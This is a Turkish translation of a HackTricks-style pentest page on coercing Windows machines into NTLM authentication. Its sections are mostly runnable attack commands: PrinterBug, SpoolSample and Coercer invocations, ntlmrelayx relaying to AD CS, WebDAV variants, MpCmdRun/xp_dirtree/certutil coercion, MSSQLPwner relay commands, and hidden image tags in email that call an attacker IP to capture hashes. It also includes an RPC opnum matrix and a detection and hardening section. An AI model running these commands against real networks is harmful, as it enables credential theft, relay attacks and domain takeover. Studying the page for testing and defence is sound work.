# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>NTLM Ayrıcalıklı Kimlik Doğrulamasını Zorla

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers), üçüncü taraf bağımlılıklarını önlemek için MIDL derleyicisi kullanılarak C# ile kodlanmış bir **uzak kimlik doğrulama tetikleyicileri** **koleksiyonudur** .

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>Spooler Hizmetinin Kötüye Kullanılması

_**Print Spooler**_ hizmeti **etkinse,** önceden bilinen bazı AD kimlik bilgilerini kullanarak Etki Alanı Denetleyicisinin yazdırma sunucusundan yeni yazdırma işleriyle ilgili bir **güncelleme** **isteyebilir** ve yalnızca bildirimi bir sisteme **göndermesini söyleyebilirsiniz**.\
Yazıcı bildirimi rastgele bir sisteme gönderdiğinde, o **sisteme karşı kimlik doğrulaması yapması** gerektiğini unutmayın: **sistem**. Bu nedenle saldırgan, _**Print Spooler**_ hizmetine rastgele bir sisteme karşı kimlik doğrulaması yaptırabilir ve hizmet bu kimlik doğrulamasında **bilgisayar hesabını kullanır** .

Arka planda, klasik **PrinterBug** ilkel yöntemi **`RpcRemoteFindFirstPrinterChangeNotificationEx`** işlevini **`\\PIPE\\spoolss`** üzerinden kötüye kullanır. Saldırgan önce bir yazıcı/sunucu tanıtıcısı açar, ardından `pszLocalMachine` içinde sahte bir istemci adı sağlar; böylece hedef spooler, **saldırganın kontrolündeki ana bilgisayara geri** bir bildirim kanalı oluşturur. Bu nedenle sonuç, doğrudan kod yürütme değil, **giden kimlik doğrulamayı zorlama** olur.<sup>[[2]](#references)</sup>\
Spooler'ın kendisinde **RCE/LPE** arıyorsanız [PrintNightmare](printnightmare.md) sayfasına bakın. Bu sayfa **zorlama ve aktarıma** odaklanır.

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>Etki alanındaki Windows sunucularını bulma

Windows ana bilgisayarlarını listelemek için PowerShell kullanın. Sunucular genellikle en yüksek öncelikli hedeflerdir; bu nedenle önce onlara odaklanın:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>Dinlemede olan Spooler hizmetlerini bulma

@mysmartlogin'in (Vincent Le Toux) [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket) aracının biraz değiştirilmiş bir sürümünü kullanarak Spooler Hizmetinin dinlemede olup olmadığını kontrol edin:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Linux'ta `rpcdump.py` de kullanabilir ve **MS-RPRN** protokolünü arayabilirsiniz:

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

Ya da Linux'tan **NetExec/CrackMapExec** ile ana makineleri hızlıca test edin:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

Yalnızca spooler uç noktasının var olup olmadığını kontrol etmek yerine **zorlama yüzeylerini numaralandırmak** istiyorsanız **Coercer tarama modunu** kullanın:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

Bu yararlıdır; çünkü uç noktanın EPM'de görünmesi yalnızca yazdırma RPC arayüzünün kayıtlı olduğunu gösterir. Bu, mevcut ayrıcalıklarınızla her zorlama yöntemine erişilebileceğini veya ana bilgisayarın kullanılabilir bir kimlik doğrulama akışı oluşturacağını **garanti etmez** .

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>Hizmetten rastgele bir ana bilgisayara karşı kimlik doğrulaması yapmasını isteme

[SpoolSample'ı orijinal deposundan](https://github.com/leechristensen/SpoolSample) derleyebilirsiniz.

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

veya Linux kullanıyorsanız [**3xocyte'nin dementor.py**](https://github.com/NotMedic/NetNTLMtoSilverTicket) ya da [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) kullanabilirsiniz

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

**Coercer** ile spooler arayüzlerini doğrudan hedefleyebilir ve hangi RPC yönteminin açık olduğunu tahmin etmek zorunda kalmazsınız:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>Moderni RPC-over-TCP-geri çağırmaları

Başarılı bir `RpcRemoteFindFirstPrinterChangeNotificationEx` çağrısının TCP/445 üzerinden trafik oluşturması gerektiğini varsaymayın. **Windows 11 22H2 ve sonraki sürümlerde yazdırma iletişimleri varsayılan olarak TCP üzerinden RPC kullanır**; Politika veya `RpcUseNamedPipeProtocol=1` bu özelliği yeniden etkinleştirmediği sürece adlandırılmış kanallar üzerinden RPC devre dışıdır. Bu nedenle, yalnızca eski SMB'yi dinleyen dinleyiciler tetikleyicinin gönderildiğini bildirebilir ancak geri çağrıyı hiçbir zaman alamaz. Microsoft, normal yazdırma RPC'si için TCP/135'i (Uç Nokta Eşleyicisi) ve dinamik RPC bağlantı noktalarını belgeliyor; kuruluşlar bu aralığı kısıtlayabilir veya sabit bir yazdırma RPC bağlantı noktası seçebilir.<sup>[[10]](#references)</sup>

Güncel **Impacket `ntlmrelayx.py`** , varsayılan olarak TCP/135 üzerinde etkinleştirilmiş bir RPC aktarma sunucusu ve küçük bir Uç Nokta Eşleyicisi içerir. Bu destek, özellikle gösterilmiş bir PrinterBug-to-AD-CS zinciri için Haziran 2025'te birleştirildi; böylece kurban SMB/WebDAV'ye geri dönmese bile kimliği doğrulanmış RPC geri çağrısı aktarılabiliyor.<sup>[[11]](#references)</sup>

RPC aktarma/EPM desteği **Impacket 0.13.0 ve sonraki sürümlerde** bulunur. Eksik bir TCP/135 dinleyicisini hata ayıklamadan önce, daha eski paketlenmiş bir `ntlmrelayx.py` sürümünün çalıştırılmadığını doğrulayın; yardım çıktısında her iki RPC sunucusu anahtarı da görünmelidir.<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

Aktarma çıktısında `Setting up RPC Server on port 135` ve `RPCD: Received connection` ifadelerini arayın. RPC çağrısı beklenen bir hatayı döndürüyor ancak dinleyiciye hiçbir şey ulaşmıyorsa kurbanın yazdırma RPC aktarım politikasını, giden trafiğe yönelik filtrelemeyi, DNS çözümlemesini ve TCP/135'in başka bir işlem tarafından kullanılıp kullanılmadığını kontrol edin. Ayrıca `ntlmrelayx`'in `--no-rpc-server` ile başlatılmadığından emin olun.

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>WebClient ile SMB yerine HTTP'yi zorlama

Hâlâ **adlandırılmış kanallar üzerinden RPC** kullanan sistemlerde (eski sürümler veya politikayla yeniden etkinleştirilmiş davranış), klasik PrinterBug genellikle `\\attacker\share` hedefine bir **SMB** kimlik doğrulaması oluşturur; bu da **yakalama**, **HTTP hedeflerine aktarma** veya **SMB imzalamanın bulunmadığı durumlarda aktarma** için hâlâ yararlıdır.\
Ancak **SMB'den SMB'ye** aktarma, çoğu zaman **SMB imzalama** nedeniyle engellenir; bu nedenle operatörler bunun yerine **HTTP/WebDAV** kimlik doğrulamasını zorlamayı tercih edebilir. Bu, yukarıda açıklanan RPC-over-TCP davranışı için bir geri dönüş yöntemi değildir.

Hedefte **WebClient** hizmeti çalışıyorsa, Windows'un **HTTP üzerinden WebDAV** kullanmasını sağlayacak biçimde dinleyici belirtilebilir:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

Bu yöntem, zorlanan bağlantıda SMB aktarılabilirliğine güvenmeyi önlediği için **`ntlmrelayx --adcs`** veya diğer HTTP aktarma hedefleriyle zincirleme kullanımda özellikle yararlıdır. Önemli nokta, HTTP/WebDAV çeşidinin çalışması için kurbanda **WebClient'ın çalışıyor olması gerektiğidir** .

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>Sınırsız Yetkilendirme ile birleştirme

Bir saldırgan [Sınırsız Yetkilendirme](unconstrained-delegation.md) için yapılandırılmış bir bilgisayarı ele geçirmişse, **yazıcıyı bu bilgisayara kimlik doğrulaması yapmaya zorlayabilir**. Ardından yazıcı bilgisayar hesabının **TGT** 'si, sınırsız yetkilendirme ana bilgisayarında belleğe önbelleğe alınır; saldırgan bunu [Bileti Aktar](pass-the-ticket.md) yöntemiyle alıp yeniden kullanabilir.

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Tespit ve güçlendirme notları

Yazdırma yapmayan bir DC, PAW veya sunucudan PrinterBug'ı kaldırmanın en güvenilir yolu, Biriktirici'yi durdurup devre dışı bırakmaktır. Yazdırmanın gerekli olduğu yerlerde, geri çağrı yolunda TCP/445'i engellemenin yeterli olduğunu varsaymak yerine olası tüm aktarma hedeflerini (SMB sunucusu imzalama, LDAP imzalama/kanal bağlama ve AD CS gibi HTTP hizmetlerinde EPA) güçlendirin.<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

Ana bilgisayarın hâlâ **yerel yazdırma** özelliğine ihtiyacı varsa, daha dar kapsamlı bir denetim olan GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled` kullanılabilir. Bu, hizmet yerel olarak kullanılabilir durumda kalırken yazdırma biriktiricisinin uzak istemci bağlantılarını (ve yazıcı paylaşımını) kabul etmesini engeller; ayarı uyguladıktan sonra yazdırma biriktiricisini yeniden başlatın, ardından yukarıdaki MS-RPRN erişilebilirlik kontrollerini tekrarlayın.<sup>[[13]](#references)</sup>

Algılama, MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab` adresine yapılan kimliği doğrulanmış bir çağrıyla (özellikle yerel olmayan geri çağırma değeri içeren 62/65 opnum'larıyla) yazdırma biriktiricisi ana bilgisayarından hemen sonra gerçekleşen bir SMB, HTTP veya RPC giden bağlantısını ilişkilendirmelidir. Yalnızca `\PIPE\spoolss` erişimini değil, **arayüz UUID'si/opnum ve kaynak/hedef çiftlerini** temel alın; çünkü güncel yazdırma yığınlarında geri çağırma RPC-over-TCP üzerinden gerçekleşebilir.<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>RPC kimlik doğrulamasını zorla

[Zorlayıcı](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC UNC yolu zorlama matrisi (giden kimlik doğrulamasını tetikleyen arayüzler/opnum'lar)
- MS-RPRN (Yazdırma Sistemi Uzak Protokolü)
  - Adlandırılmış kanal: \\PIPE\\spoolss
  - Arayüz UUID'si: 12345678-1234-abcd-ef00-0123456789ab
  - Opnum'lar: 62 RpcRemoteFindFirstPrinterChangeNotification; 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - Araçlar: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR (Yazdırma Sistemi Asenkron Uzak Protokolü)
  - Adlandırılmış kanal: \\PIPE\\spoolss
  - Arayüz UUID'si: 76f03f96-cdfd-44fc-a22c-64950a001209
  - Notlar: aynı yazdırma biriktiricisi kanalındaki asenkron yazdırma arayüzü; belirli bir ana bilgisayarda erişilebilir yöntemleri sıralamak için Coercer kullanın<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR (Şifreleme Dosya Sistemi Uzak Protokolü)
  - Adlandırılmış kanallar: \\PIPE\\efsrpc (ayrıca \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon üzerinden)
  - Arayüz UUID'leri: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - Sıklıkla kötüye kullanılan opnum'lar: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - Araç: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM (DFS Ad Alanı Yönetimi)
  - Adlandırılmış kanal: \\PIPE\\netdfs
  - Arayüz UUID'si: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - Opnum'lar: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - Araç: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (Dosya Sunucusu Uzaktan VSS)
  - Adlandırılmış kanal: \\PIPE\\FssagentRpc
  - EĞER UUID: a8e0653c-2744-4389-a61d-7373df8b2292
  - Opnum'lar: 8 IsPathSupported; 9 IsPathShadowCopied
  - Araç: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (Olay Günlüğüne Uzaktan Erişim)
  - Adlandırılmış kanal: \\PIPE\\even
  - EĞER UUID: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - Opnum: 9 ElfrOpenBELW
  - Araç: CheeseOunce<sup>[[1]](#references)</sup>

Not: Bu yöntemler, UNC yolu taşıyabilen parametreleri kabul eder (ör. `\\attacker\share`). İşlendiğinde Windows, bu UNC yoluna makine/kullanıcı bağlamında kimlik doğrulaması yaparak NetNTLM yakalanmasını veya aktarımını mümkün kılar.\
Yazdırma biriktiricisinin kötüye kullanımı için **MS-RPRN opnum 65** , protokol belirtimi sunucunun `pszLocalMachine` tarafından belirtilen istemciye geri bir bildirim kanalı oluşturduğunu açıkça belirttiği için en yaygın ve en iyi belgelenmiş temel yöntem olmaya devam ediyor.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: ElfrOpenBELW (opnum 9) zorlaması
- Arayüz: \\PIPE\\even üzerinden MS-EVEN (IF UUID 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- Çağrı imzası: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- Etki: hedef, sağlanan yedek günlük yolunu açmaya çalışır ve saldırganın denetimindeki UNC yolunda kimlik doğrulaması yapar.<sup>[[1]](#references)</sup>
- Pratik kullanım: Tier 0 varlıklarının (DC/RODC/Citrix vb.) NetNTLM göndermesini zorlayıp ardından bunu AD CS uç noktalarına (ESC8/ESC11 senaryoları) veya diğer ayrıcalıklı hizmetlere aktarmak.<sup>[[1]](#references)</sup>

## PrivExchange

`PrivExchange` saldırısı, **Exchange Server'ın `PushSubscription` özelliğinde** bulunan bir kusurdan kaynaklanır. Bu özellik, posta kutusu olan herhangi bir etki alanı kullanıcısının Exchange sunucusunu HTTP üzerinden istemcinin sağladığı herhangi bir ana bilgisayara kimlik doğrulaması yapmaya zorlamasına olanak tanır.

Varsayılan olarak **Exchange hizmeti SYSTEM olarak çalışır** ve aşırı ayrıcalıklara sahiptir (özellikle, **2019 Toplu Güncelleştirmesi öncesinde etki alanında WriteDacl ayrıcalıklarına** sahiptir). Bu kusur, **bilgilerin LDAP'ye aktarılmasını ve ardından etki alanının NTDS veritabanının çıkarılmasını** sağlamak için kötüye kullanılabilir. LDAP'e aktarmanın mümkün olmadığı durumlarda da bu güvenlik açığı, etki alanındaki diğer ana bilgisayarlara kimlik doğrulaması yapmak ve kimlik doğrulama isteklerini aktarmak için kullanılabilir. Bu saldırının başarıyla istismar edilmesi, kimliği doğrulanmış herhangi bir etki alanı kullanıcısı hesabıyla Etki Alanı Yöneticisi'ne anında erişim sağlar.

## <span class="translation-source-anchor" id="inside-windows"></span>Windows İçinde

Windows makinesinin içindeyseniz, Windows'u ayrıcalıklı hesaplar kullanarak bir sunucuya bağlanmaya şu komutla zorlayabilirsiniz:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

Ya da şu diğer tekniği kullanın: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

NTLM kimlik doğrulamasını zorlamak için certutil.exe lolbin'ini (Microsoft imzalı ikili dosya) kullanmak mümkündür:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTML enjeksiyonu

### <span class="translation-source-anchor" id="via-email"></span>E-posta yoluyla

Ele geçirmek istediğiniz makinede oturum açan kullanıcının **e-posta adresini** biliyorsanız, ona örneğin 1x1 boyutunda bir görsel içeren **bir e-posta** gönderebilirsiniz:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

Kurban e-postayı açtığında Windows kimlik doğrulamaya çalışır.

### <span class="translation-source-anchor" id="mitm"></span>Ortadaki adam (MitM)

Bir MitM saldırısı gerçekleştirebiliyor ve kurbanın görüntülediği bir sayfaya HTML enjekte edebiliyorsanız, şu tür bir görsel enjekte etmeyi deneyin:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>NTLM kimlik doğrulamasını zorlamanın ve oltalamanın diğer yolları


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>NTLMv1'i kırma

[NTLMv1 sorgulamalarını yakalayabiliyorsanız, bunların nasıl kırılacağını buradan okuyun](../ntlm/index.html#ntlmv1-attack).\
_NTLMv1'i kırmak için Responder sorgulamasını "1122334455667788" olarak ayarlamanız gerektiğini unutmayın_



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Unit 42 – Kimlik Doğrulama Zorlaması Gelişmeye Devam Ediyor](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (İşlem numarası 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: EventLog Uzaktan Yönetim Protokolü](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (İşlem numarası 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – Windows tarafından zorlanan kimlik doğrulama yöntemleri](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – Windows 11'de yazdırma için RPC bağlantı güncellemeleri](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – ntlmrelayx için RPC aktarma sunucusu ve Uç Nokta Eşleyicisi](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0 sürümü](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – İlke CSP'si: Yazdırma Biriktiricisinin istemci bağlantılarını kabul etmesine izin ver](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
